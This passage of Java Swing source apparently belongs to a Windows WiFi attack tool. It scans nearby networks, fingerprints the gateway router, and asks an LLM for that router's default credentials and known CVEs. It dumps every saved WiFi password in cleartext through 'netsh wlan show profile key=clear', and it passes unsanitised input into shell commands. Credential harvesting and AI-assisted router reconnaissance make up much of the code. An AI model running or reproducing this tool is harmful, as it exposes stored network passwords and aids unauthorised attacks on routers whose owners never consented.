            } finally {
                attackRunning.set(false);
                SwingUtilities.invokeLater(() -> {
                    startAttackBtn.setEnabled(true);
                    stopBtn.setEnabled(false);
                });
            }
        }).start();
    }

    // ===== Network Scanning =====

    private static void scanNetworks() {
        scanBtn.setEnabled(false);
        statusLabel.setText("Scanning...");
        tableModel.setRowCount(0);
        routerInfoLabel.setText("Scanning...");
        signalStrengthLabel.setText("Signal: --");

        new Thread(() -> {
            try {
                appendToLog("[WIFI] === Network Scan ===\n", "important");

                // Router / Gateway info via ipconfig
                Process ipconfig = Runtime.getRuntime().exec("ipconfig");
                StringBuilder ipOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(ipconfig.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) ipOut.append(line).append("\n");
                }
                ipconfig.waitFor();
                Pattern gwPat = Pattern.compile("Default Gateway[ .:]+([\\d.]+)");
                Matcher gwMat = gwPat.matcher(ipOut.toString());
                lastGateway = gwMat.find() ? gwMat.group(1) : "";
                appendToLog("[WIFI] Gateway: " + (lastGateway.isEmpty() ? "not found" : lastGateway) + "\n", "info");

                String routerInfo = "";
                if (!lastGateway.isEmpty()) {
                    identifyRouterModel();
                    routerInfo = "Gateway: " + lastGateway;
                    if (!lastRouterModel.isEmpty()) routerInfo += " (" + lastRouterModel + ")";
                }

                // Connected interface info
                Process ssidProc = Runtime.getRuntime().exec("netsh wlan show interfaces");
                StringBuilder ssidOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(ssidProc.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) ssidOut.append(line).append("\n");
                }
                ssidProc.waitFor();

                Pattern conSsidP = Pattern.compile("SSID[ .:]+(.+)");
                Matcher conSsidM = conSsidP.matcher(ssidOut.toString());
                if (conSsidM.find()) {
                    String connected = conSsidM.group(1).trim();
                    routerInfo += " | Connected: " + connected;
                    appendToLog("[WIFI] Connected to: " + connected + "\n", "info");
                }

                Pattern conBssidP = Pattern.compile("BSSID[ .:]+([\\da-fA-F:-]+)");
                Matcher conBssidM = conBssidP.matcher(ssidOut.toString());
                if (conBssidM.find()) {
                    String cbssid = conBssidM.group(1).trim();
                    routerInfo += " | BSSID: " + cbssid;
                }

                Pattern sigP = Pattern.compile("Signal[ .:]+(\\d+)%");
                Matcher sigM = sigP.matcher(ssidOut.toString());
                if (sigM.find()) {
                    String sig = sigM.group(1);
                    routerInfo += " | Signal: " + sig + "%";
                    final String fsig = sig;
                    SwingUtilities.invokeLater(() -> signalStrengthLabel.setText("Signal: " + fsig + "%"));
                }

                Pattern rateP = Pattern.compile("Receive rate[ .:]+([\\d.]+)");
                Matcher rateM = rateP.matcher(ssidOut.toString());
                if (rateM.find()) routerInfo += " | Rate: " + rateM.group(1) + " Mbps";

                // Scan all networks
                Process scanProc = Runtime.getRuntime().exec("netsh wlan show networks mode=bssid");
                StringBuilder scanOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(scanProc.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) scanOut.append(line).append("\n");
                }
                scanProc.waitFor();

                String scanText = scanOut.toString();
                String[] sections = scanText.split("(?=SSID \\d+ : )");
                Pattern ssidP = Pattern.compile("SSID \\d+ : (.+)");
                Pattern bssidP = Pattern.compile("BSSID \\d+[ .:]+([\\da-fA-F:-]+)");
                Pattern signalP = Pattern.compile("Signal[ .:]+(\\d+)%");
                Pattern channelP = Pattern.compile("Channel[ .:]+(\\d+)");
                Pattern encryptionP = Pattern.compile("(WPA2?|WEP|WPA3|Open|802\\.1X)");
                Pattern authP = Pattern.compile("Authentication[ .:]+(.+)");
                Pattern bandP = Pattern.compile("Band[ .:]+([\\w. ]+)");
                Pattern rateScanP = Pattern.compile("(\\d+\\.?\\d*)\\s*Mbps");

                Set<String> seenBssids = new HashSet<>();
                List<String[]> networks = new ArrayList<>();

                for (String section : sections) {
                    if (section.trim().isEmpty()) continue;
                    Matcher ssidM = ssidP.matcher(section);
                    if (!ssidM.find()) continue;
                    String ssid = ssidM.group(1).trim();

                    Matcher bssidM = bssidP.matcher(section);
                    while (bssidM.find()) {
                        String bssid = bssidM.group(1).trim().toUpperCase();
                        if (seenBssids.contains(bssid)) continue;
                        seenBssids.add(bssid);

                        String signal = "", channel = "", freq = "", encryption = "", auth = "", band = "", rates = "";
                        int bssidStart = bssidM.start();
                        String bssidSection = section.substring(Math.max(0, bssidStart - 60), Math.min(section.length(), bssidStart + 400));

                        Matcher sigM2 = signalP.matcher(bssidSection);
                        if (sigM2.find()) signal = sigM2.group(1);

                        Matcher chM = channelP.matcher(bssidSection);
                        if (chM.find()) {
                            channel = chM.group(1);
                            int ch = Integer.parseInt(channel);
                            freq = ch <= 13 ? "2412" : (ch <= 64 ? "5180" : (ch <= 144 ? "5260" : "5745"));
                            try { freq = String.valueOf(ch <= 13 ? 2412 + (ch - 1) * 5 : (ch <= 64 ? 5180 + (ch - 36) * 5 : 5745)); } catch (Exception ignored) {}
                        }

                        Matcher encM = encryptionP.matcher(bssidSection);
                        if (encM.find()) encryption = encM.group(1);

                        Matcher authM = authP.matcher(bssidSection);
                        if (authM.find()) auth = authM.group(1).trim();

                        Matcher bandM = bandP.matcher(bssidSection);
                        if (bandM.find()) band = bandM.group(1).trim();

                        // Collect supported rates
                        Matcher rateM2 = rateScanP.matcher(bssidSection);
                        Set<String> rateSet = new LinkedHashSet<>();
                        while (rateM2.find()) rateSet.add(rateM2.group(1));
                        rates = String.join(", ", rateSet);
                        if (rates.length() > 30) rates = rates.substring(0, 30) + "...";

                        networks.add(new String[]{ssid, bssid, signal, channel, freq, encryption, auth, band, rates});
                    }
                }

                final String ri = routerInfo;
                if (networks.isEmpty()) {
                    appendToLog("[WIFI] No networks found. Try running as Administrator.\n", "debug");
                    SwingUtilities.invokeLater(() -> statusLabel.setText("No networks (need Admin?)"));
                } else {
                    appendToLog("[WIFI] Found " + networks.size() + " networks\n", "info");
                    SwingUtilities.invokeLater(() -> {
                        for (String[] row : networks) tableModel.addRow(row);
                        statusLabel.setText("Found " + networks.size() + " network(s)");
                        routerInfoLabel.setText(ri);
                    });
                }

            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    appendToLog("[WIFI] Scan error: " + ex.getMessage() + "\n", "error");
                    statusLabel.setText("Scan failed");
                });
            } finally {
                SwingUtilities.invokeLater(() -> scanBtn.setEnabled(true));
            }
        }).start();
    }

    // ===== Grok Integration =====

    private static void queryGrokRouterVulns() {
        if (lastGateway.isEmpty()) {
            appendToLog("[WIFI] Scan networks first to get gateway info.\n", "info");
            return;
        }
        grokRouterBtn.setEnabled(false);
        statusLabel.setText("Querying Grok AI for router vulns...");
        appendToLog("[WIFI] === Grok Router Vulnerability Query ===\n", "important");
        appendToLog("[WIFI] Router: " + lastGateway + "\n", "info");

        new Thread(() -> {
            try {
                // Detect router model first
                identifyRouterModel();

                String routerModelInfo = lastRouterModel.isEmpty() ? "unknown model" : lastRouterModel;
                String question = "What are known vulnerabilities for router at gateway " + lastGateway +
                    " (model: " + routerModelInfo + ")?" +
                    " I found this network on a WiFi scan. List common default credentials, " +
                    "known CVEs, and security issues for this specific model. Format as a concise security report.";
                String response = askQuickHarness(question, "You are a router security analyst. Be concise and accurate.");

                if (response != null && !response.isEmpty()) {
                    appendToLog("[WIFI] Grok Response:\n" + response + "\n", "ai");
                    SwingUtilities.invokeLater(() -> {
                        statusLabel.setText("Grok analysis complete");
                    });
                } else {
                    appendToLog("[WIFI] Grok returned no data\n", "debug");
                    SwingUtilities.invokeLater(() -> statusLabel.setText("Grok: no response"));
                }

            } catch (Exception ex) {
                appendToLog("[WIFI] Grok error: " + ex.getMessage() + "\n", "error");
                SwingUtilities.invokeLater(() -> statusLabel.setText("Grok query failed"));
            } finally {
                SwingUtilities.invokeLater(() -> grokRouterBtn.setEnabled(true));
            }
        }).start();
    }

    // ===== External Tool Launcher =====

    private static void launchInTerminal(String title, String command) {
        try {
            String cmdLine = "cmd.exe /c start \"" + title + "\" " + command;
            Runtime.getRuntime().exec(cmdLine);
            appendToLog("[WIFI] Launched: " + command + "\n", "info");
        } catch (Exception ex) {
            appendToLog("[WIFI] Failed to launch terminal: " + ex.getMessage() + "\n", "error");
        }
    }

    private static String findAvailableInterface() {
        try {
            Process p = Runtime.getRuntime().exec("netsh wlan show interfaces");
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"));
            String line;
            Pattern nameP = Pattern.compile("Name[ .:]+(.+)");
            Pattern stateP = Pattern.compile("State[ .:]+connected", Pattern.CASE_INSENSITIVE);
            String name = null;
            boolean connected = false;
            while ((line = br.readLine()) != null) {
                Matcher nm = nameP.matcher(line);
                if (nm.find()) name = nm.group(1).trim();
                if (stateP.matcher(line).find()) connected = true;
            }
            br.close();
            p.waitFor();
            if (name != null && connected) return name;
        } catch (Exception ignored) {}
        return null;
    }

    // ===== Router Model Identification =====

    private static void identifyRouterModel() {
        if (lastGateway.isEmpty()) return;
        try {
            // Try HTTP probe to get router model from web interface
            String[] probeUrls = {
                "http://" + lastGateway + "/",
                "http://" + lastGateway + "/login",
                "http://" + lastGateway + "/cgi-bin/luci",
                "http://" + lastGateway + "/status"
            };
            for (String probeUrl : probeUrls) {
                try {
                    URL url = new URL(probeUrl);
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setConnectTimeout(2000);
                    conn.setReadTimeout(2000);
                    conn.setInstanceFollowRedirects(false);
                    conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
                    conn.connect();

                    String server = conn.getHeaderField("Server");
                    String wwwAuth = conn.getHeaderField("WWW-Authenticate");
                    String realm = conn.getHeaderField("X-REALM");

                    if (server != null && !server.isEmpty()) {
                        lastRouterModel = server;
                        appendToLog("[WIFI] Router model (HTTP Server): " + server + "\n", "info");
                    }
                    if (wwwAuth != null && wwwAuth.toLowerCase().contains("realm=")) {
                        String extractedRealm = wwwAuth.replaceAll(".*?realm=\"?([^\"]+)\"?.*", "$1");
                        if (!extractedRealm.equals(wwwAuth)) {
                            lastRouterModel = extractedRealm;
                            appendToLog("[WIFI] Router model (WWW-Auth): " + extractedRealm + "\n", "info");
                        }
                    }
                    if (realm != null && !realm.isEmpty()) {
                        lastRouterModel = realm;
                        appendToLog("[WIFI] Router model (X-REALM): " + realm + "\n", "info");
                    }

                    // Try fetching login page and parsing for brand/model
                    if (!probeUrl.contains("/login")) {
                        conn.disconnect();
                        continue;
                    }
                    try (BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8))) {
                        String body;
                        StringBuilder html = new StringBuilder();
                        while ((body = br.readLine()) != null) html.append(body);
                        String htmlStr = html.toString().toLowerCase();
                        String[] brands = {"tp-link", "tplink", "d-link", "dlink", "netgear", "asus",
                            "linksys", "huawei", "mikrotik", "ubiquiti", "cisco", "mercusys",
                            "tenda", "xiaomi", "zyxel", "arcadyan", "technicolor"};
                        for (String brand : brands) {
                            if (htmlStr.contains(brand)) {
                                lastRouterModel = brand.substring(0, 1).toUpperCase() + brand.substring(1);
                                appendToLog("[WIFI] Router brand detected from page: " + lastRouterModel + "\n", "info");
                                break;
                            }
                        }
                    }
                    conn.disconnect();
                } catch (Exception ignored) {}
                if (!lastRouterModel.isEmpty()) break;
            }

            // Try MAC OUI lookup as fallback via arp/a
            if (lastRouterModel.isEmpty()) {
                Process arpProc = Runtime.getRuntime().exec("arp -a " + lastGateway);
                try (BufferedReader br = new BufferedReader(new InputStreamReader(arpProc.getInputStream(), "CP437"))) {
                    String line;
                    while ((line = br.readLine()) != null) {
                        String low = line.toLowerCase();
                        String[] ouiVendors = {"tp-link", "tplink", "d-link", "dlink", "netgear",
                            "asus", "linksys", "huawei", "cisco", "mikrotik", "ubiquiti",
                            "tenda", "xiaomi", "zyxel", "intel", "realtek", "broadcom", "qualcomm"};
                        for (String v : ouiVendors) {
                            if (low.contains(v)) {
                                lastRouterModel = v.substring(0, 1).toUpperCase() + v.substring(1);
                                appendToLog("[WIFI] Router model (MAC OUI via arp): " + lastRouterModel + "\n", "info");
                                break;
                            }
                        }
                        if (!lastRouterModel.isEmpty()) break;
                    }
                }
            }

            // Try nslookup on router hostname
            if (lastRouterModel.isEmpty()) {
                Process nslookup = Runtime.getRuntime().exec("nslookup " + lastGateway);
                try (BufferedReader br = new BufferedReader(new InputStreamReader(nslookup.getInputStream(), "CP437"))) {
                    String line;
                    while ((line = br.readLine()) != null) {
                        String low = line.toLowerCase();
                        String[] vendors = {"tp-link", "tplink", "d-link", "dlink", "netgear",
                            "asus", "linksys", "huawei", "cisco", "mikrotik", "router"};
                        for (String v : vendors) {
                            if (low.contains(v)) {
                                lastRouterModel = v.substring(0, 1).toUpperCase() + v.substring(1);
                                appendToLog("[WIFI] Router model (nslookup): " + lastRouterModel + "\n", "info");
                                break;
                            }
                        }
                        if (!lastRouterModel.isEmpty()) break;
                    }
                }
            }

            if (lastRouterModel.isEmpty()) {
                appendToLog("[WIFI] Router model could not be determined automatically\n", "debug");
                appendToLog("[WIFI] To add manual: create Resources/router_info.txt with format: gateway=model\n", "info");
            } else {
                routerInfoLabel.setText("Router: " + lastRouterModel + " (" + lastGateway + ")");
            }

        } catch (Exception ex) {
            appendToLog("[WIFI] Router ID error: " + ex.getMessage() + "\n", "debug");
        }
    }

    // ===== Utilities =====

    // ===== Local WiFi Management =====

    private static void listSavedNetworks() {
        appendToLog("[WIFI] === Saved Profiles ===\n", "important");
        savedProfileListModel.clear();
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec("netsh wlan show profiles");
                StringBuilder out = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) out.append(line).append("\n");
                }
                p.waitFor();

                Pattern profP = Pattern.compile("All User Profile[ .:]+(.+)");
                Matcher m = profP.matcher(out.toString());
                List<String> profiles = new ArrayList<>();
                while (m.find()) profiles.add(m.group(1).trim());

                if (profiles.isEmpty()) {
                    SwingUtilities.invokeLater(() -> {
                        localInfoArea.setText("No saved profiles found.");
                        appendToLog("[WIFI] No saved profiles\n", "debug");
                    });
                } else {
                    SwingUtilities.invokeLater(() -> {
                        for (String prof : profiles) savedProfileListModel.addElement(prof);
                        localInfoArea.setText(profiles.size() + " saved profile(s).\nDouble-click a profile to view its password.\nUse 'Show All Passwords' to dump all.");
                        appendToLog("[WIFI] Found " + profiles.size() + " saved profile(s)\n", "info");
                    });
                }
            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText("Error: " + ex.getMessage());
                    appendToLog("[WIFI] Profile list error: " + ex.getMessage() + "\n", "error");
                });
            }
        }).start();
    }

    private static void forgetSelectedNetwork() {
        String sel = savedProfileList.getSelectedValue();
        if (sel == null) { appendToLog("[WIFI] Select a profile to forget.\n", "info"); return; }
        final String profile = sel;

        appendToLog("[WIFI] Forgetting profile: " + profile + "\n", "info");
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec("netsh wlan delete profile name=\"" + profile + "\"");
                StringBuilder out = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) out.append(line).append("\n");
                }
                p.waitFor();

                String result = out.toString();
                appendToLog("[netsh] " + result.replace("\n", "\n  "), "debug");

                if (result.toLowerCase().contains("deleted") || result.toLowerCase().contains("removed")) {
                    SwingUtilities.invokeLater(() -> {
                        savedProfileListModel.removeElement(profile);
                        localInfoArea.setText("Profile \"" + profile + "\" forgotten.");
                        appendToLog("[WIFI] Profile \"" + profile + "\" deleted\n", "result");
                    });
                } else {
                    SwingUtilities.invokeLater(() -> {
                        localInfoArea.setText("Failed to forget \"" + profile + "\".\n" + result);
                        appendToLog("[WIFI] Failed to delete profile\n", "error");
                    });
                }
            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText("Error: " + ex.getMessage());
                    appendToLog("[WIFI] Forget error: " + ex.getMessage() + "\n", "error");
                });
            }
        }).start();
    }

    private static void showProfilePassword(String profile) {
        appendToLog("[WIFI] Fetching password for: " + profile + "\n", "info");
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec("netsh wlan show profile name=\"" + profile + "\" key=clear");
                StringBuilder out = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) out.append(line).append("\n");
                }
                p.waitFor();

                String output = out.toString();
                Pattern keyP = Pattern.compile("Key Content[ .:]+(.+)", Pattern.CASE_INSENSITIVE);
                Matcher km = keyP.matcher(output);
                String password = km.find() ? km.group(1).trim() : "[No password / Open network]";

                String auth = "";
                Pattern authP2 = Pattern.compile("Authentication[ .:]+(.+)");
                Matcher am = authP2.matcher(output);
                if (am.find()) auth = am.group(1).trim();

                String encryption = "";
                Pattern encP2 = Pattern.compile("Encryption[ .:]+(.+)");
                Matcher em = encP2.matcher(output);
                if (em.find()) encryption = em.group(1).trim();

                final String fpwd = password;
                final String fauth = auth;
                final String fenc = encryption;
                SwingUtilities.invokeLater(() -> {
                    String info = "Profile: " + profile +
                        "\nAuth: " + (fauth.isEmpty() ? "N/A" : fauth) +
                        "\nEncryption: " + (fenc.isEmpty() ? "N/A" : fenc) +
                        "\nPassword: " + fpwd;
                    localInfoArea.setText(info);
                    appendToLog("[WIFI] Password for " + profile + ": " + fpwd + "\n", "result");
                });
            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText("Error fetching password: " + ex.getMessage());
                    appendToLog("[WIFI] Password fetch error: " + ex.getMessage() + "\n", "error");
                });
            }
        }).start();
    }

    private static void showAllPasswords() {
        appendToLog("[WIFI] === Dumping All Saved Passwords ===\n", "important");
        new Thread(() -> {
            try {
                // First get all profiles
                Process listP = Runtime.getRuntime().exec("netsh wlan show profiles");
                StringBuilder listOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(listP.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) listOut.append(line).append("\n");
                }
                listP.waitFor();

                Pattern profP = Pattern.compile("All User Profile[ .:]+(.+)");
                Matcher pm = profP.matcher(listOut.toString());
                List<String> profiles = new ArrayList<>();
                while (pm.find()) profiles.add(pm.group(1).trim());

                if (profiles.isEmpty()) {
                    SwingUtilities.invokeLater(() -> {
                        localInfoArea.setText("No saved profiles found.");
                        appendToLog("[WIFI] No saved WiFi profiles found.\n", "info");
                    });
                    return;
                }

                StringBuilder fullDump = new StringBuilder();
                fullDump.append("Saved WiFi Passwords (").append(profiles.size()).append(" profiles):\n");
                fullDump.append("=" .repeat(50)).append("\n");

                for (String profile : profiles) {
                    Process p = Runtime.getRuntime().exec("netsh wlan show profile name=\"" + profile + "\" key=clear");
                    StringBuilder out = new StringBuilder();
                    try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"))) {
                        String line; while ((line = br.readLine()) != null) out.append(line).append("\n");
                    }
                    p.waitFor();

                    String output = out.toString();
                    Pattern keyP = Pattern.compile("Key Content[ .:]+(.+)", Pattern.CASE_INSENSITIVE);
                    Matcher km = keyP.matcher(output);
                    String password = km.find() ? km.group(1).trim() : "[Open/No Key]";

                    Pattern authP2 = Pattern.compile("Authentication[ .:]+(.+)");
                    Matcher am = authP2.matcher(output);
                    String auth = am.find() ? am.group(1).trim() : "?";

                    fullDump.append(profile).append(" (").append(auth).append("): ").append(password).append("\n");
                }

                final String dumpText = fullDump.toString();
                appendToLog(dumpText + "\n", "result");

                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText(dumpText);
                    appendToLog("[WIFI] Full password dump has been logged above.\n", "info");
                });

            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText("Error: " + ex.getMessage());
                    appendToLog("[WIFI] Password dump error: " + ex.getMessage() + "\n", "error");
                });
            }
        }).start();
    }

    private static void pingTarget() {
        String target = pingTargetField.getText().trim();
        if (target.isEmpty()) { appendToLog("[WIFI] Enter a hostname or IP to ping.\n", "info"); return; }

        pingBtn.setEnabled(false);
        appendToLog("[WIFI] === Ping: " + target + " ===\n", "important");

        new Thread(() -> {
            try {
                long start = System.currentTimeMillis();
                Process p = Runtime.getRuntime().exec("ping -n 4 " + target);
                StringBuilder out = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) out.append(line).append("\n");
                }
                int exitCode = p.waitFor();
                long elapsed = System.currentTimeMillis() - start;

                String output = out.toString();

                // Parse statistics
                Pattern sentP = Pattern.compile("Sent = (\\d+)");
                Pattern receivedP = Pattern.compile("Received = (\\d+)");
                Pattern lostP = Pattern.compile("Lost = (\\d+)");
                Pattern avgP = Pattern.compile("Average = (\\d+)ms");
                Pattern minP = Pattern.compile("Minimum = (\\d+)ms");
                Pattern maxP = Pattern.compile("Maximum = (\\d+)ms");

                int sent = findInt(sentP, output);
                int received = findInt(receivedP, output);
                int lost = findInt(lostP, output);
                String avg = findStr(avgP, output);
                String min = findStr(minP, output);
                String max = findStr(maxP, output);

                boolean reachable = exitCode == 0 && received > 0;

                String summary = "Ping to " + target + " (" + elapsed + "ms total):\n" +
                    "  Packets: Sent=" + sent + ", Received=" + received + ", Lost=" + lost + "\n" +
                    (reachable ? "  RTT: Min=" + min + "ms, Max=" + max + "ms, Avg=" + avg + "ms" : "  Host unreachable");

                appendToLog("[WIFI] " + summary + "\n", reachable ? "result" : "error");

                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText(summary + "\n\nRaw output:\n" + output.substring(0, Math.min(output.length(), 500)));
                    String icon = reachable ? "REACHABLE" : "UNREACHABLE";
                    statusLabel.setText("Ping " + target + ": " + icon + " (" + avg + "ms avg)");
                });

            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    localInfoArea.setText("Ping error: " + ex.getMessage());
                    appendToLog("[WIFI] Ping error: " + ex.getMessage() + "\n", "error");
                });
            } finally {
                SwingUtilities.invokeLater(() -> pingBtn.setEnabled(true));
            }
        }).start();
    }

    private static int findInt(Pattern p, String text) {
        Matcher m = p.matcher(text);
        return m.find() ? Integer.parseInt(m.group(1)) : 0;
    }

    private static String findStr(Pattern p, String text) {
        Matcher m = p.matcher(text);
        return m.find() ? m.group(1) : "?";
    }

    private static String buildProfileXml(String ssid, String password) {
        return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
            "<WLANProfile xmlns=\"http://www.microsoft.com/networking/WLAN/profile/v1\">\n" +
            "  <name>" + xmlEscape(ssid) + "</name>\n" +
            "  <SSIDConfig>\n" +
            "    <SSID>\n" +
            "      <name>" + xmlEscape(ssid) + "</name>\n" +
            "    </SSID>\n" +
            "  </SSIDConfig>\n" +
            "  <connectionType>ESS</connectionType>\n" +
            "  <connectionMode>auto</connectionMode>\n" +
            "  <MSM>\n" +
            "    <security>\n" +
            "      <authEncryption>\n" +
            "        <authentication>WPA2PSK</authentication>\n" +
            "        <encryption>AES</encryption>\n" +
            "        <useOneX>false</useOneX>\n" +
            "      </authEncryption>\n" +
            "      <sharedKey>\n" +
            "        <keyType>passPhrase</keyType>\n" +
            "        <protected>false</protected>\n" +
            "        <keyMaterial>" + xmlEscape(password) + "</keyMaterial>\n" +
            "      </sharedKey>\n" +
            "    </security>\n" +
            "  </MSM>\n" +
            "</WLANProfile>";
    }

    private static String xmlEscape(String s) {
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&apos;");
    }

    private static String maskPassword(String pwd) {
        if (pwd.length() <= 4) return pwd;
        return pwd.substring(0, 2) + "****" + pwd.substring(pwd.length() - 2);
    }

    private static String askQuickHarness(String prompt, String guide) {
        if (!spawner.main_frame.requireAiKey(spawner.main_frame.mainFrameInstance, "WiFi Grok Vulns")) return null;
        try {
            harness_provider_store.load();
            harness_provider_config chosen = null;
            String model = null;
            for (harness_provider_config p : harness_provider_store.enabled()) {
                if (p.cached_models != null && !p.cached_models.isEmpty() && p.has_key()) { chosen = p; model = p.cached_models.get(0); break; }
            }
            if (chosen == null) for (harness_provider_config p : harness_provider_store.all()) if (p.has_key()) { chosen = p; model = p.cached_models!=null&&!p.cached_models.isEmpty()?p.cached_models.get(0):"openai/gpt-oss-120b"; break; }
            if (chosen == null || model == null) return null;
            List<harness_api_client.Msg> msgs = new ArrayList<>();
            msgs.add(new harness_api_client.Msg("system", guide));
            msgs.add(new harness_api_client.Msg("user", prompt));
            AtomicBoolean cancel = new AtomicBoolean(false);
            return harness_api_client.streamChat(chosen, model, msgs, 0.2, 4096, cancel, null);
        } catch (Exception e) { return null; }
    }
}
